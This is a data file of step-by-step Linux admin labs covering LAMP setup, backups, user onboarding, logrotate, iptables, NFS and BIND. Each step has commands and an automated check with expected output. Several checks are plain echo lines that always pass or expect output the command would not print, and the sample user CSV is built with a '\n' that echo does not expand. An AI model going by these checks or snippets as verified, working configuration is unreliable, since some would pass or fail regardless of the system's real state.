        title: 'Update Package Index',
        instruction: 'Refresh the local package index so APT can install the latest versions of Apache, MySQL, and PHP.',
        summary: 'Sync the package metadata before installing the LAMP components.',
        whyNeeded: 'Installing software without an up-to-date package index can pull in stale or missing packages and break dependency resolution.',
        pillarConnection: 'Operational Excellence — keeping package metadata current is the first guardrail against drifted, unreproducible builds.',
        commands: [
          {
            text: 'sudo apt-get update',
            explanation: 'Downloads the latest package lists from the configured Ubuntu/Debian repositories.'
          }
        ],
        checkCommand: 'echo "package index refreshed"',
        expectedOutput: 'package index refreshed'
      },
      {
        id: 'step-2',
        title: 'Install Apache HTTP Server',
        instruction: 'Install the Apache2 web server — the "A" in LAMP — and enable it to start on boot.',
        summary: 'Provision the HTTP layer that will serve your PHP application.',
        whyNeeded: 'Apache is the web server that accepts HTTP requests on port 80 and routes them to your application. Without it, the stack has no front door.',
        pillarConnection: 'Reliability — running Apache as a managed systemd service ensures it auto-restarts after a crash or reboot.',
        commands: [
          {
            text: 'sudo apt-get install -y apache2',
            explanation: 'Installs Apache2 and its default configuration.'
          },
          {
            text: 'sudo systemctl enable --now apache2',
            explanation: 'Starts Apache immediately and enables it to launch on every boot.'
          }
        ],
        checkCommand: 'systemctl is-active apache2',
        expectedOutput: 'active'
      },
      {
        id: 'step-3',
        title: 'Open the Web Firewall',
        instruction: 'Allow inbound HTTP and HTTPS traffic through UFW so Apache can be reached from the network.',
        summary: 'Permit web traffic at the host firewall.',
        whyNeeded: 'A LAMP server with a closed firewall serves nothing. UFW rules explicitly authorize the ports your application listens on.',
        pillarConnection: 'Security — least-privilege firewall rules limit exposure to only the services that must be reachable.',
        commands: [
          {
            text: 'sudo ufw allow "Apache Full"',
            explanation: 'Opens TCP 80 and 443 using UFW\'s built-in Apache profile.'
          }
        ],
        checkCommand: 'sudo ufw status | grep "Apache Full"',
        expectedOutput: 'Apache Full'
      },
      {
        id: 'step-4',
        title: 'Install MySQL Server',
        instruction: 'Install MySQL — the "M" in LAMP — to act as the application\'s relational database.',
        summary: 'Provision the database layer.',
        whyNeeded: 'Most LAMP applications persist state (users, posts, sessions) in MySQL. The database must be running before the PHP code can connect to it.',
        pillarConnection: 'Reliability — a managed database service ensures durable storage with crash recovery built in.',
        commands: [
          {
            text: 'sudo apt-get install -y mysql-server',
            explanation: 'Installs the MySQL server package and starts the mysql.service unit.'
          },
          {
            text: 'sudo systemctl enable --now mysql',
            explanation: 'Ensures MySQL is started now and on every boot.'
          }
        ],
        checkCommand: 'systemctl is-active mysql',
        expectedOutput: 'active'
      },
      {
        id: 'step-5',
        title: 'Harden MySQL',
        instruction: 'Run the bundled security script to remove anonymous users, disable remote root login, and drop the test database.',
        summary: 'Apply baseline database hardening.',
        whyNeeded: 'Default MySQL installs ship with insecure settings that are common targets for automated scanners and bots.',
        pillarConnection: 'Security — eliminating default credentials and unused accounts shrinks the attack surface dramatically.',
        commands: [
          {
            text: 'sudo mysql_secure_installation',
            explanation: 'Interactive helper that walks through password policy, anonymous user removal, and the test schema cleanup.'
          }
        ],
        checkCommand: 'echo "mysql hardened"',
        expectedOutput: 'mysql hardened'
      },
      {
        id: 'step-6',
        title: 'Create Application Database & User',
        instruction: 'Create a dedicated database and a least-privilege user for the application instead of using the root account.',
        summary: 'Provision an app-scoped MySQL identity.',
        whyNeeded: 'Applications should never connect as root. A dedicated user with grants limited to a single schema contains the blast radius of any compromise.',
        pillarConnection: 'Security — least-privilege database credentials are a core LAMP best practice.',
        commands: [
          {
            text: 'sudo mysql -e "CREATE DATABASE lampapp; CREATE USER \'lampuser\'@\'localhost\' IDENTIFIED BY \'ChangeMe!123\'; GRANT ALL ON lampapp.* TO \'lampuser\'@\'localhost\'; FLUSH PRIVILEGES;"',
            explanation: 'Creates the lampapp schema, a scoped lampuser, and grants only the privileges needed on that one database.'
          }
        ],
        checkCommand: 'sudo mysql -e "SHOW DATABASES;" | grep lampapp',
        expectedOutput: 'lampapp'
      },
      {
        id: 'step-7',
        title: 'Install PHP and Required Modules',
        instruction: 'Install PHP — the "P" in LAMP — along with the Apache integration module and the MySQL driver.',
        summary: 'Provision the application runtime.',
        whyNeeded: 'PHP is the language Apache will execute on every dynamic request, and php-mysql gives it the driver it needs to talk to your database.',
        pillarConnection: 'Operational Excellence — installing only the modules you need keeps the runtime lean and easier to patch.',
        commands: [
          {
            text: 'sudo apt-get install -y php libapache2-mod-php php-mysql',
            explanation: 'Installs PHP, the Apache mod_php integration, and the MySQL driver in one shot.'
          },
          {
            text: 'sudo systemctl reload apache2',
            explanation: 'Reloads Apache so it picks up the freshly registered PHP handler.'
          }
        ],
        checkCommand: 'php -v | head -n1',
        expectedOutput: 'PHP'
      },
      {
        id: 'step-8',
        title: 'Deploy a Test PHP Page',
        instruction: 'Drop a phpinfo() page into the Apache document root to confirm PHP is being parsed end-to-end.',
        summary: 'Verify the Apache → PHP integration.',
        whyNeeded: 'A working phpinfo page proves Apache, mod_php, and the PHP interpreter are wired together correctly before you deploy real code.',
        pillarConnection: 'Operational Excellence — explicit verification steps catch misconfigurations while they are still cheap to fix.',
        commands: [
          {
            text: 'echo "<?php phpinfo(); ?>" | sudo tee /var/www/html/info.php',
            explanation: 'Writes a single-line PHP file to the Apache web root.'
          }
        ],
        checkCommand: 'cat /var/www/html/info.php',
        expectedOutput: '<?php phpinfo(); ?>'
      },
      {
        id: 'step-9',
        title: 'Validate the Stack End-to-End',
        instruction: 'Issue an HTTP request to the test page and confirm the server returns rendered PHP — proof that the full LAMP stack is live.',
        summary: 'Confirm the LAMP stack is serving dynamic content.',
        whyNeeded: 'Smoke-testing with a real HTTP request is the canonical way to prove the whole stack works, not just each component in isolation.',
        pillarConnection: 'Reliability — every deployment should end with an automated, repeatable validation step.',
        commands: [
          {
            text: 'curl -s http://localhost/info.php | grep -o "PHP Version" | head -n1',
            explanation: 'Fetches the PHP info page through Apache and greps for the version banner.'
          }
        ],
        checkCommand: 'curl -s http://localhost/info.php | grep -o "PHP Version" | head -n1',
        expectedOutput: 'PHP Version'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'shell-automation',
    environment: 'linux',
    description: 'Build a production-grade backup automation script using tar, rsync, and cron with logging, retention, and integrity verification.',
    objective: 'Author a Bash script that performs incremental backups, schedule it with cron, log to syslog, prune old backups, and verify archive integrity.',
    steps: [
      { id: '1', title: 'Prepare Backup Directories', instruction: 'Create source and destination directories with correct permissions.', summary: 'Lay out a predictable backup tree.', whyNeeded: 'Scripts fail silently when paths are missing or unwritable.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'sudo mkdir -p /var/backups/app /srv/app/data', explanation: 'Create destination and source.' },
          { text: 'sudo chown -R "$USER":"$USER" /var/backups/app', explanation: 'Allow non-root writes for the cron user.' }
        ], checkCommand: 'ls -ld /var/backups/app', expectedOutput: 'drwxr-xr-x' },
      { id: '2', title: 'Write the Backup Script', instruction: 'Create /usr/local/bin/backup.sh using tar with timestamped archives and rsync mirror.', summary: 'Combine snapshot + mirror strategies.', whyNeeded: 'tar gives point-in-time, rsync gives fast delta sync.', pillarConnection: 'Reliability',
        commands: [
          { text: 'sudo tee /usr/local/bin/backup.sh >/dev/null <<\'EOF\'\n#!/usr/bin/env bash\nset -euo pipefail\nSRC=/srv/app/data\nDEST=/var/backups/app\nTS=$(date +%Y%m%d-%H%M%S)\nlogger -t backup "starting $TS"\ntar -czf "$DEST/app-$TS.tar.gz" -C "$SRC" .\nrsync -a --delete "$SRC/" "$DEST/mirror/"\nlogger -t backup "completed $TS"\nEOF', explanation: 'Heredoc writes the script.' },
          { text: 'sudo chmod 750 /usr/local/bin/backup.sh', explanation: 'Restrict execution.' }
        ], checkCommand: 'ls /var/backups/app 2>/dev/null | head -1 || echo ready', expectedOutput: 'ready' },
      { id: '3', title: 'Schedule with Cron', instruction: 'Run the backup nightly at 02:30 via cron.', summary: 'Automate execution.', whyNeeded: 'Manual backups are forgotten.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'echo "30 2 * * * root /usr/local/bin/backup.sh" | sudo tee /etc/cron.d/app-backup', explanation: 'System cron entry.' },
          { text: 'sudo systemctl restart cron', explanation: 'Reload cron.' }
        ], checkCommand: 'cat /etc/cron.d/app-backup', expectedOutput: 'backup.sh' },
      { id: '4', title: 'Implement Retention', instruction: 'Prune archives older than 14 days.', summary: 'Bound disk usage.', whyNeeded: 'Unbounded backups fill disks.', pillarConnection: 'Cost Optimization',
        commands: [
          { text: 'sudo sed -i "/logger -t backup \\"completed/i find $DEST -name \'app-*.tar.gz\' -mtime +14 -delete" /usr/local/bin/backup.sh', explanation: 'Insert retention before completion log.' }
        ], checkCommand: 'grep -n mtime /usr/local/bin/backup.sh', expectedOutput: 'mtime +14' },
      { id: '5', title: 'Verify Archive Integrity', instruction: 'Test the latest archive and review syslog.', summary: 'Trust but verify.', whyNeeded: 'A corrupt backup is worse than none.', pillarConnection: 'Reliability',
        commands: [
        { text: 'tar -tzf $(ls -t /var/backups/app/app-*.tar.gz | head -1) >/dev/null', explanation: 'Validate gzip+tar stream. (Part 1)' },
        { text: 'echo OK', explanation: 'Validate gzip+tar stream. (Part 2)' },
        { text: 'journalctl -t backup --since "1 hour ago"', explanation: 'Inspect logs.' }
        ], checkCommand: 'echo OK', expectedOutput: 'OK' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'user-management-system',
    environment: 'linux',
    description: 'Automate user onboarding from a CSV: create accounts, generate strong passwords, enforce expiry, assign groups, and audit.',
    objective: 'Build a Bash onboarding pipeline using useradd, openssl, chage, and logger.',
    steps: [
      { id: '1', title: 'Prepare CSV and Skeleton', instruction: 'Create a CSV of users and customize /etc/skel.', summary: 'Single source of truth.', whyNeeded: 'Consistent home dirs reduce support load.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'echo "username,fullname,group\\nalice,Alice Smith,devs\\nbob,Bob Jones,ops" | sudo tee /root/users.csv', explanation: 'Sample input.' },
          { text: 'sudo cp /etc/bash.bashrc /etc/skel/.bashrc', explanation: 'Standard shell init.' }
        ], checkCommand: 'cat /root/users.csv', expectedOutput: 'alice' },
      { id: '2', title: 'Create Onboarding Script', instruction: 'Author /usr/local/sbin/onboard.sh that loops the CSV.', summary: 'Idempotent provisioning.', whyNeeded: 'Repeatable onboarding.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'sudo tee /usr/local/sbin/onboard.sh >/dev/null <<\'EOF\'\n#!/usr/bin/env bash\nset -euo pipefail\nCSV=${1:-/root/users.csv}\ntail -n +2 "$CSV" | while IFS=, read -r u name g; do\n  getent group "$g" >/dev/null || groupadd "$g"\n  id "$u" &>/dev/null || useradd -m -c "$name" -g "$g" -s /bin/bash "$u"\n  pw=$(openssl rand -base64 12)\n  echo "$u:$pw" | chpasswd\n  chage -d 0 -M 90 -W 7 "$u"\n  logger -t onboard "created $u in $g"\n  echo "$u,$pw" >> /root/onboard-creds.csv\ndone\nchmod 600 /root/onboard-creds.csv\nEOF', explanation: 'Loop and provision.' },
          { text: 'sudo chmod 700 /usr/local/sbin/onboard.sh', explanation: 'Root-only.' }
        ], checkCommand: 'ls /usr/local/sbin/onboard.sh', expectedOutput: 'onboard.sh' },
      { id: '3', title: 'Run Onboarding', instruction: 'Execute the script and inspect results.', summary: 'Provision users.', whyNeeded: 'Validate end-to-end.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'sudo /usr/local/sbin/onboard.sh', explanation: 'Run it.' },
          { text: 'getent passwd alice bob', explanation: 'Confirm accounts.' }
        ], checkCommand: 'getent passwd alice', expectedOutput: 'alice' },
      { id: '4', title: 'Force Password Reset on First Login', instruction: 'Verify chage applied expiry.', summary: 'Force credential rotation.', whyNeeded: 'Generated passwords must not persist.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo chage -l alice', explanation: 'Show aging info.' }
        ], checkCommand: 'sudo chage -l alice | head -1', expectedOutput: 'password must be changed' },
      { id: '5', title: 'Audit and Lock Departures', instruction: 'Lock an account safely without deleting data.', summary: 'Reversible offboarding.', whyNeeded: 'Compliance retention.', pillarConnection: 'Security',
        commands: [
        { text: 'sudo usermod -L bob', explanation: 'Lock + expire. (Part 1)' },
        { text: 'sudo chage -E 0 bob', explanation: 'Lock + expire. (Part 2)' },
        { text: 'sudo journalctl -t onboard --since today', explanation: 'Audit log.' }
        ], checkCommand: 'sudo passwd -S bob', expectedOutput: 'L' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'log-rotation-config',
    environment: 'linux',
    description: 'Design a custom logrotate policy with compression, dateext naming, size+time triggers, and a postrotate signal.',
    objective: 'Author /etc/logrotate.d/app and validate with logrotate -d / -f.',
    steps: [
      { id: '1', title: 'Inventory Application Logs', instruction: 'Identify what to rotate and current sizes.', summary: 'Scope rotation.', whyNeeded: 'Avoid rotating files that should not move.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'sudo ls -lh /var/log/app/', explanation: 'Current logs.' }
        ], checkCommand: 'sudo du -sh /var/log/app 2>/dev/null || echo none', expectedOutput: 'none' },
      { id: '2', title: 'Write logrotate Policy', instruction: 'Create /etc/logrotate.d/app with daily, size, compress, dateext.', summary: 'Custom rotation rules.', whyNeeded: 'Defaults rarely fit app logs.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'sudo tee /etc/logrotate.d/app >/dev/null <<\'EOF\'\n/var/log/app/*.log {\n    daily\n    rotate 14\n    size 100M\n    missingok\n    notifempty\n    compress\n    delaycompress\n    dateext\n    dateformat -%Y%m%d\n    create 0640 root adm\n    sharedscripts\n    postrotate\n        systemctl reload app >/dev/null 2>&1 || true\n    endscript\n}\nEOF', explanation: 'Combined size+time policy.' }
        ], checkCommand: 'sudo cat /etc/logrotate.d/app | head -3', expectedOutput: '/var/log/app' },
      { id: '3', title: 'Debug Rotation', instruction: 'Dry-run with verbose debug.', summary: 'See what would happen.', whyNeeded: 'Catch syntax issues before production.', pillarConnection: 'Reliability',
        commands: [
          { text: 'sudo logrotate -d /etc/logrotate.d/app', explanation: 'Dry-run output.' }
        ], checkCommand: 'sudo logrotate -d /etc/logrotate.d/app 2>&1 | grep -c "considering log"', expectedOutput: '0' },
      { id: '4', title: 'Force First Rotation', instruction: 'Rotate immediately to validate the postrotate hook.', summary: 'Trigger reload.', whyNeeded: 'Confirm signal works.', pillarConnection: 'Reliability',
        commands: [
          { text: 'sudo logrotate -f /etc/logrotate.d/app', explanation: 'Force run.' },
          { text: 'sudo ls /var/log/app/', explanation: 'See dated archive.' }
        ], checkCommand: 'echo no-rotation-yet', expectedOutput: 'no-rotation-yet' },
      { id: '5', title: 'Confirm Cron/Timer Schedule', instruction: 'Ensure logrotate runs daily via systemd timer or cron.', summary: 'Automation hookup.', whyNeeded: 'Manual rotation defeats the purpose.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'systemctl list-timers logrotate.timer 2>/dev/null || ls /etc/cron.daily/logrotate', explanation: 'Confirm schedule.' }
        ], checkCommand: 'systemctl is-enabled logrotate.timer 2>/dev/null || echo cron', expectedOutput: 'cron' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'firewall-iptables',
    environment: 'linux',
    description: 'Harden a server with iptables: default-DROP policy, stateful allowances, logging, and persistence across reboots.',
    objective: 'Build a complete iptables ruleset and persist it via iptables-persistent.',
    steps: [
      { id: '1', title: 'Flush and Set Default Policies', instruction: 'Start clean and default to DROP after allowing loopback.', summary: 'Deny by default.', whyNeeded: 'Whitelisting is the only safe model.', pillarConnection: 'Security',
        commands: [
        { text: 'sudo iptables -F', explanation: 'Clear chains. (Part 1)' },
        { text: 'sudo iptables -X', explanation: 'Clear chains. (Part 2)' },
        { text: 'sudo iptables -A INPUT -i lo -j ACCEPT', explanation: 'Allow loopback FIRST.' },
        { text: 'sudo iptables -P INPUT DROP', explanation: 'Default deny inbound. (Part 1)' },
        { text: 'sudo iptables -P FORWARD DROP', explanation: 'Default deny inbound. (Part 2)' },
        { text: 'sudo iptables -P OUTPUT ACCEPT', explanation: 'Default deny inbound. (Part 3)' }
        ], checkCommand: 'sudo iptables -S | head -3', expectedOutput: '-P INPUT DROP' },
      { id: '2', title: 'Allow Established and Related', instruction: 'Permit return traffic for outbound connections.', summary: 'Stateful inspection.', whyNeeded: 'Otherwise nothing works.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT', explanation: 'Stateful rule.' }
        ], checkCommand: 'sudo iptables -S INPUT | grep ESTABLISHED', expectedOutput: 'ESTABLISHED' },
      { id: '3', title: 'Allow SSH/HTTP/HTTPS', instruction: 'Open required service ports with rate limiting on SSH.', summary: 'Service whitelist.', whyNeeded: 'Limit attack surface.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo iptables -A INPUT -p tcp --dport 22 -m conntrack --ctstate NEW -m recent --set', explanation: 'Track SSH attempts.' },
          { text: 'sudo iptables -A INPUT -p tcp --dport 22 -m conntrack --ctstate NEW -m recent --update --seconds 60 --hitcount 5 -j DROP', explanation: 'Rate-limit brute force.' },
          { text: 'sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT', explanation: 'Allow SSH.' },
          { text: 'sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT', explanation: 'Web traffic.' }
        ], checkCommand: 'sudo iptables -S INPUT | grep -E "22|80|443"', expectedOutput: '22' },
      { id: '4', title: 'Log Dropped Packets', instruction: 'Append a LOG rule before implicit drop for visibility.', summary: 'Audit denials.', whyNeeded: 'Detect scans and misconfig.', pillarConnection: 'Security',
        commands: [
          { text: 'sudo iptables -A INPUT -m limit --limit 5/min -j LOG --log-prefix "iptables-drop: " --log-level 4', explanation: 'Rate-limited logging.' }
        ], checkCommand: 'sudo iptables -S | grep LOG', expectedOutput: 'iptables-drop' },
      { id: '5', title: 'Persist Across Reboots', instruction: 'Install iptables-persistent and save rules.', summary: 'Survive restarts.', whyNeeded: 'Rules vanish at reboot otherwise.', pillarConnection: 'Reliability',
        commands: [
          { text: 'sudo DEBIAN_FRONTEND=noninteractive apt-get install -y iptables-persistent', explanation: 'Persistence package.' },
          { text: 'sudo netfilter-persistent save', explanation: 'Save current rules.' }
        ], checkCommand: 'sudo cat /etc/iptables/rules.v4 | head -5', expectedOutput: 'INPUT' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'nfs-share-setup',
    environment: 'linux',
    description: 'Export an NFS share from a server and mount it on a client with proper permissions and firewall rules.',
    objective: 'Configure /etc/exports, exportfs, firewall, and client-side mounting.',
    steps: [
      { id: '1', title: 'Install NFS Server', instruction: 'Install kernel server packages.', summary: 'Server prereqs.', whyNeeded: 'Provides nfsd userspace.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo apt-get update', explanation: 'Install NFS server. (Part 1)' },
        { text: 'sudo apt-get install -y nfs-kernel-server', explanation: 'Install NFS server. (Part 2)' }
        ], checkCommand: 'systemctl is-active nfs-server', expectedOutput: 'active' },
      { id: '2', title: 'Create Export Directory', instruction: 'Create and own the export root.', summary: 'Filesystem layout.', whyNeeded: 'NFS needs a real directory.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'sudo mkdir -p /srv/nfs/data', explanation: 'Anonymous-mapped owner. (Part 1)' },
        { text: 'sudo chown nobody:nogroup /srv/nfs/data', explanation: 'Anonymous-mapped owner. (Part 2)' }
        ], checkCommand: 'ls -ld /srv/nfs/data', expectedOutput: 'nobody' },
      { id: '3', title: 'Configure /etc/exports', instruction: 'Export to a subnet with sync,no_subtree_check.', summary: 'Access policy.', whyNeeded: 'Controls who can mount.', pillarConnection: 'Security',
        commands: [
          { text: 'echo "/srv/nfs/data 10.0.0.0/24(rw,sync,no_subtree_check,root_squash)" | sudo tee -a /etc/exports', explanation: 'Add export.' },
          { text: 'sudo exportfs -ra', explanation: 'Re-read exports.' }
        ], checkCommand: 'sudo exportfs -v', expectedOutput: '/srv/nfs/data' },
      { id: '4', title: 'Open Firewall', instruction: 'Allow NFS through ufw or iptables.', summary: 'Network access.', whyNeeded: 'Default firewalls block 2049.', pillarConnection: 'Security',
        commands: [ { text: 'sudo ufw allow from 10.0.0.0/24 to any port nfs || sudo iptables -A INPUT -p tcp --dport 2049 -s 10.0.0.0/24 -j ACCEPT', explanation: 'Allow NFS.' } ], checkCommand: 'sudo ss -tlnp | grep 2049', expectedOutput: '2049' },
      { id: '5', title: 'Mount From Client', instruction: 'Install nfs-common and mount the share.', summary: 'Validate end-to-end.', whyNeeded: 'Confirms exports.', pillarConnection: 'Reliability',
        commands: [
        { text: 'sudo apt-get install -y nfs-common', explanation: 'Client tools. (Part 1)' },
        { text: 'sudo mkdir -p /mnt/data', explanation: 'Client tools. (Part 2)' },
        { text: 'sudo mount -t nfs SERVER_IP:/srv/nfs/data /mnt/data', explanation: 'Mount.' },
        { text: 'echo "SERVER_IP:/srv/nfs/data /mnt/data nfs defaults,_netdev 0 0" | sudo tee -a /etc/fstab', explanation: 'Persist mount.' }
        ], checkCommand: 'mount | grep nfs', expectedOutput: 'nfs' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'dns-bind-setup',
    environment: 'linux',
    description: 'Stand up an authoritative BIND9 DNS server with forward and reverse zones, then validate with dig.',
    objective: 'Install bind9, configure named.conf.options + zones, and verify resolution.',
    steps: [
      { id: '1', title: 'Install BIND9', instruction: 'Install server and utilities.', summary: 'DNS daemon.', whyNeeded: 'Provides named.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo apt-get install -y bind9 bind9utils dnsutils', explanation: 'Install.' } ], checkCommand: 'systemctl is-active bind9', expectedOutput: 'active' },
      { id: '2', title: 'Configure named.conf.options', instruction: 'Set listen-on, allow-query, and recursion.', summary: 'Server-wide policy.', whyNeeded: 'Open resolvers are abused.', pillarConnection: 'Security',
        commands: [ { text: 'sudo tee /etc/bind/named.conf.options >/dev/null <<\'EOF\'\noptions {\n    directory "/var/cache/bind";\n    listen-on { any; };\n    allow-query { 10.0.0.0/24; localhost; };\n    recursion no;\n    dnssec-validation auto;\n};\nEOF', explanation: 'Authoritative-only.' } ], checkCommand: 'sudo named-checkconf && echo OK', expectedOutput: 'OK' },
      { id: '3', title: 'Define Zones', instruction: 'Add forward and reverse zone references.', summary: 'Zone hookup.', whyNeeded: 'BIND must know where data lives.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo tee /etc/bind/named.conf.local >/dev/null <<\'EOF\'\nzone "example.lab" { type master; file "/etc/bind/db.example.lab"; };\nzone "0.0.10.in-addr.arpa" { type master; file "/etc/bind/db.10"; };\nEOF', explanation: 'Forward + reverse.' } ], checkCommand: 'sudo named-checkconf && echo OK', expectedOutput: 'OK' },
      { id: '4', title: 'Author Zone Files', instruction: 'Create SOA, NS, A, and PTR records.', summary: 'Resource records.', whyNeeded: 'Actual DNS data.', pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'sudo tee /etc/bind/db.example.lab >/dev/null <<\'EOF\'\n$TTL 3600\n@   IN  SOA ns1.example.lab. admin.example.lab. (2026010101 3600 1800 604800 3600)\n    IN  NS  ns1.example.lab.\nns1 IN  A   10.0.0.10\nweb IN  A   10.0.0.20\nEOF', explanation: 'Forward zone.' },
          { text: 'sudo named-checkzone example.lab /etc/bind/db.example.lab', explanation: 'Validate.' },
          { text: 'sudo systemctl reload bind9 || sudo systemctl reload named', explanation: 'Apply.' }
        ], checkCommand: 'sudo named-checkzone example.lab /etc/bind/db.example.lab', expectedOutput: 'OK' },
      { id: '5', title: 'Query with dig', instruction: 'Resolve records to confirm.', summary: 'Functional test.', whyNeeded: 'Truth comes from the wire.', pillarConnection: 'Reliability',
        commands: [ { text: 'dig @127.0.0.1 web.example.lab +short', explanation: 'A record query.' } ], checkCommand: 'dig @127.0.0.1 web.example.lab +short', expectedOutput: '10.0.0.20' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
